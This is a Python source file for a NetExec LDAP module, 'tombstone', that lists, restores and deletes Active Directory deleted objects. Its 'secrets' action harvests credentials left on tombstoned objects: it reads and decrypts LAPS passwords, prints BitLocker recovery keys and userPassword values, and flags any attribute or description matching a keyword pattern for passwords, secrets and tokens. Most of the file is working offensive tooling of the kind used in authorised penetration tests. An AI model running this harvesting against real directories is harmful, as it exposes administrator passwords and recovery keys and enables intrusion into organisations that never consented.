import json
import re
from collections import Counter

from impacket.ldap.ldap import LDAPSessionError, MODIFY_DELETE, MODIFY_REPLACE
from impacket.ldap.ldapasn1 import Control, SimplePagedResultsControl

from nxc.helpers.misc import CATEGORY
from nxc.parsers.ldap_results import parse_result_attributes
from nxc.protocols.ldap.laps import LAPSv2Extract

SHOW_DELETED_OID = "1.2.840.113556.1.4.417"
SHOW_RECYCLED_OID = "1.2.840.113556.1.4.2064"

# lDAPDisplayNames (lowercased) whose value on a deleted object is a credential on its own.
SECRET_ATTRS = {
    "cascadelegacypwd",
    "ms-mcs-admpwd",
    "mslaps-password",
    "mslaps-encryptedpassword",
    "msfve-recoverypassword",
    "userpassword",
    "unixuserpassword",
}
NOTE_ATTRS = {"description", "info", "comment"}
KEYWORD = re.compile(r"(pass|pwd|secret|cred|legacy|vnc|token|recoverykey|recoverypassword)", re.I)


class NXCModule:
    """Module by Fabrizzio: @Fabrizzio53 (secrets action by @4ndr3w6)"""

    name = "tombstone"
    description = "Query, restore, delete and dump retained secrets from AD deleted objects"
    supported_protocols = ["ldap"]
    category = CATEGORY.ENUMERATION

    def options(self, context, module_options):
        """
        ACTION      Specify the action to execute: query, restore, delete or secrets. Default is query.
        ID          The id of which object you want to restore.
        DN          The DN of which object you want to delete.
        ATTRS       (secrets) Extra comma-separated attribute names to request and treat as secret-bearing.
        NOTES       (secrets) true = also surface description/info/comment even when they do not look secret-ish.
        ALL         (secrets) true = print every attribute of each flagged object.

        Usage:
        nxc ldap $DC-IP -u Username -p Password -M tombstone
        nxc ldap $DC-IP -u Username -p Password -M tombstone -o ACTION=query
        nxc ldap $DC-IP -u Username -p Password -M tombstone -o ACTION=restore ID=5ad162c9-97b1-4a90-a17c-5c2aedb7d1e3
        nxc ldap $DC-IP -u Username -p Password -M tombstone -o ACTION=delete DN="CN=test,OU=Users,DC=test,DC=local"
        nxc ldap $DC-IP -u Username -p Password -M tombstone -o ACTION=secrets
        """
        self.action = module_options.get("ACTION", "query").lower()
        self.id = module_options.get("ID", "")
        self.delete_dn = module_options.get("DN", "")
        self.extra_attrs = {a.strip().lower() for a in module_options.get("ATTRS", "").split(",") if a.strip()}
        self.notes_all = str(module_options.get("NOTES", "false")).lower() == "true"
        self.dump_all = str(module_options.get("ALL", "false")).lower() == "true"
        if self.action == "restore" and not self.id:
            context.log.fail("ID is necessary when calling tombstone with the restore action")
            return False

        if self.action == "delete" and not self.delete_dn:
            context.log.fail("DN is necessary when calling tombstone with the delete action")
            return False

    def on_login(self, context, connection):
        if self.action == "query":
            self.query_deleted_objects(context, connection)
        elif self.action == "delete":
            self.delete_object(context, connection)
        elif self.action == "restore":
            self.restore_deleted_object(context, connection)
        elif self.action == "secrets":
            self.dump_secrets(context, connection)
        else:
            context.log.fail(f'The action "{self.action}" is not valid, use only one available option (query, restore, delete, secrets)')

    def show_deleted_control(self):
        return Control().setComponents(SHOW_DELETED_OID, True)

    def show_recycled_control(self):
        return Control().setComponents(SHOW_RECYCLED_OID, True)

    def search_deleted_objects(self, connection):
        return parse_result_attributes(
            connection.search(
                baseDN=f"CN=Deleted Objects,{connection.baseDN}",
                searchFilter="(isDeleted=TRUE)",
                attributes=[],
                searchControls=[self.show_deleted_control(), SimplePagedResultsControl(criticality=True, size=1000)],
            )
        )

    def restore_deleted_object(self, context, connection):
        object_dn = ""
        original_dn = ""

        context.log.highlight(f"Trying to find object with given id {self.id}")

        context.log.debug("Search Filter=(isDeleted=TRUE)")
        context.log.highlight("")

        for entries in self.search_deleted_objects(connection):
            if entries.get("distinguishedName", "").casefold() == f"CN=Deleted Objects,{connection.baseDN}".casefold():
                continue

            if self.id.casefold() == entries.get("name", "").rsplit(":", 1)[-1].casefold():
                context.log.highlight(f"{'sAMAccountName':<20}: {entries.get('sAMAccountName', '')}")
                context.log.highlight(f"{'description':<20}: {entries.get('description', '')}")
                context.log.highlight(f"{'dn':<20}: {entries.get('distinguishedName', '')}")
                context.log.highlight(f"{'ID':<20}: {entries.get('name', '').rsplit(':', 1)[-1]}")
                context.log.highlight(f"{'isDeleted':<20}: {entries.get('isDeleted', '')}")
                context.log.highlight(f"{'lastKnownParent':<20}: {entries.get('lastKnownParent', '')}")
                context.log.highlight("")

                object_dn = entries.get("distinguishedName", "")
                original_dn = object_dn.rsplit("\\0ADEL:", 1)[0] + "," + entries.get("lastKnownParent", "")
                break

        if not original_dn:
            context.log.fail(f"The object was not found with id {self.id}.")
            return False

        try:
            connection.ldap_connection.modify(dn=object_dn, modifications={"isDeleted": [(MODIFY_DELETE, [])], "distinguishedName": [(MODIFY_REPLACE, [original_dn])]}, controls=[self.show_deleted_control()])
            context.log.highlight(f"Success {original_dn} restored")
        except LDAPSessionError as e:
            context.log.fail(f"Error at trying to recover the object {e}")
            return False

    def delete_object(self, context, connection):
        context.log.highlight(f"Trying to delete {self.delete_dn}")

        try:
            connection.ldap_connection.delete(dn=self.delete_dn)
            context.log.highlight("")
            context.log.highlight(f'Success, "{self.delete_dn}" deleted')
        except LDAPSessionError as e:
            context.log.highlight("")
            context.log.fail(f'Error when trying to delete "{self.delete_dn}" {e}')

    def query_deleted_objects(self, context, connection):
        context.log.debug("Search Filter=(isDeleted=TRUE)")
        resp_parsed = self.search_deleted_objects(connection)

        if not resp_parsed:
            context.log.highlight("Could not find the Deleted Objects container, AD recycle bin might not be active")
            return False

        resp_parsed = [entries for entries in resp_parsed if entries.get("distinguishedName", "").casefold() != f"CN=Deleted Objects,{connection.baseDN}".casefold()]
        if not resp_parsed:
            context.log.highlight("No objects are in a tombstone state")
            return False

        context.log.highlight("")

        for entries in resp_parsed:
            context.log.highlight(f"{'sAMAccountName':<20}: {entries.get('sAMAccountName', '')}")
            context.log.highlight(f"{'description':<20}: {entries.get('description', '')}")
            context.log.highlight(f"{'dn':<20}: {entries.get('distinguishedName', '')}")
            context.log.highlight(f"{'ID':<20}: {entries.get('name', '').rsplit(':', 1)[-1]}")
            context.log.highlight(f"{'isDeleted':<20}: {entries.get('isDeleted', '')}")
            context.log.highlight(f"{'lastKnownParent':<20}: {entries.get('lastKnownParent', '')}")
            context.log.highlight("")

        context.log.highlight(f"Found {len(resp_parsed)} deleted objects")

    def dump_secrets(self, context, connection):
        """Harvest credential material left behind on deleted/tombstoned objects.

        Some attributes carry fPRESERVEONDELETE (searchFlags 0x8) and survive a delete even with the
        AD Recycle Bin off: Windows LAPS (msLAPS-Password / msLAPS-EncryptedPassword), legacy LAPS
        (ms-Mcs-AdmPwd) and BitLocker recovery data (msFVE-RecoveryPassword). Others (userPassword,
        custom password attributes) persist for the whole deleted-object lifetime while the Recycle
        Bin is on. Reading them still needs the matching attribute-read rights; this only flags and
        prints what the bound account can already read.
        """
        del_base = f"CN=Deleted Objects,{connection.baseDN}"
        context.log.display(f"Searching deleted objects for retained secrets: {del_base}")

        want = ["*", "msLAPS-Password", "msLAPS-EncryptedPassword", "ms-Mcs-AdmPwd",
                "cascadeLegacyPwd", "msFVE-RecoveryPassword", "userPassword", "unixUserPassword"]
        want.extend(sorted(self.extra_attrs))

        try:
            resp = parse_result_attributes(
                connection.search(
                    baseDN=del_base,
                    searchFilter="(isDeleted=TRUE)",
                    attributes=want,
                    searchControls=[self.show_deleted_control(), self.show_recycled_control(), SimplePagedResultsControl(criticality=True, size=1000)],
                )
            )
        except LDAPSessionError as e:
            context.log.fail(f"Deleted-object search failed (need read on the Deleted Objects container?): {e}")
            return False

        if not resp:
            context.log.highlight("Could not read the Deleted Objects container, or it is empty")
            return False

        secret_attrs = SECRET_ATTRS | self.extra_attrs
        hits = 0
        total = 0
        secret_counter = Counter()
        phase = {"recoverable": 0, "recycled": 0}
        for entry in resp:
            dn = entry.get("distinguishedName", "")
            if dn.casefold() == del_base.casefold():
                continue
            total += 1
            attrs = {k.lower(): (v if isinstance(v, list) else [v]) for k, v in entry.items()}

            isrec = str(attrs.get("isrecycled", [""])[0]).upper()
            phase["recycled" if isrec == "TRUE" else "recoverable"] += 1

            found = []

            if "mslaps-encryptedpassword" in attrs:
                dec = self._decrypt_laps(context, connection, attrs["mslaps-encryptedpassword"][0])
                if dec:
                    found.append(("msLAPS-EncryptedPassword", f"user={dec.get('n')} pass={dec.get('p')}"))
                else:
                    found.append(("msLAPS-EncryptedPassword", "<present, decrypt failed, need GKDI rights>"))
            if "mslaps-password" in attrs:
                txt = str(attrs["mslaps-password"][0])
                try:
                    j = json.loads(txt)
                    txt = f"user={j.get('n')} pass={j.get('p')}"
                except (ValueError, TypeError):
                    pass
                found.append(("msLAPS-Password", txt))
            if "ms-mcs-admpwd" in attrs:
                found.append(("ms-Mcs-AdmPwd", str(attrs["ms-mcs-admpwd"][0])))

            for name_l, vals in attrs.items():
                if name_l in ("mslaps-password", "mslaps-encryptedpassword", "ms-mcs-admpwd"):
                    continue
                is_secret = name_l in secret_attrs or KEYWORD.search(name_l)
                is_note = name_l in NOTE_ATTRS
                if not (is_secret or is_note):
                    continue
                for raw in vals:
                    text = raw if isinstance(raw, str) else (raw.hex() if isinstance(raw, (bytes, bytearray)) else str(raw))
                    if is_note and not self.notes_all and not KEYWORD.search(text):
                        continue
                    found.append((name_l, text))

            if not found:
                continue
            hits += 1
            for name, _value in found:
                secret_counter[name.lower()] += 1
            context.log.highlight(f"[DELETED] {dn}")
            for name, value in found:
                context.log.highlight(f"    {name}: {value}")

            if self.dump_all:
                for name_l, vals in attrs.items():
                    context.log.display(f"      {name_l} = {[str(v) for v in vals]}")

        if hits:
            context.log.success(f"{hits} deleted object(s) have potential credential material")
        else:
            context.log.display("No retained secrets on visible deleted objects (recycle bin off strips non-preserved attributes, or you lack attribute read)")

        context.log.display("--- deleted-secret summary ---")
        context.log.display(f"  objects visible          : {total} (recoverable {phase['recoverable']}, recycled {phase['recycled']})")
        context.log.display(f"  with credential material : {hits}")
        for attr, cnt in secret_counter.most_common():
            context.log.display(f"    {attr} : {cnt}")

    def _decrypt_laps(self, context, connection, raw_blob):
        try:
            d = LAPSv2Extract(
                bytes(raw_blob),
                connection.username if connection.username else "",
                connection.password if connection.password else "",
                connection.domain,
                connection.nthash if connection.nthash else "",
                connection.kerberos,
                connection.kdcHost,
                339,
                connection.dns_server,
                connection.host,
                connection.remoteName,
                connection.aesKey,
            )
            return json.loads(d.run())
        except Exception as e:
            context.log.debug(f"LAPS decrypt failed: {e}")
            return None
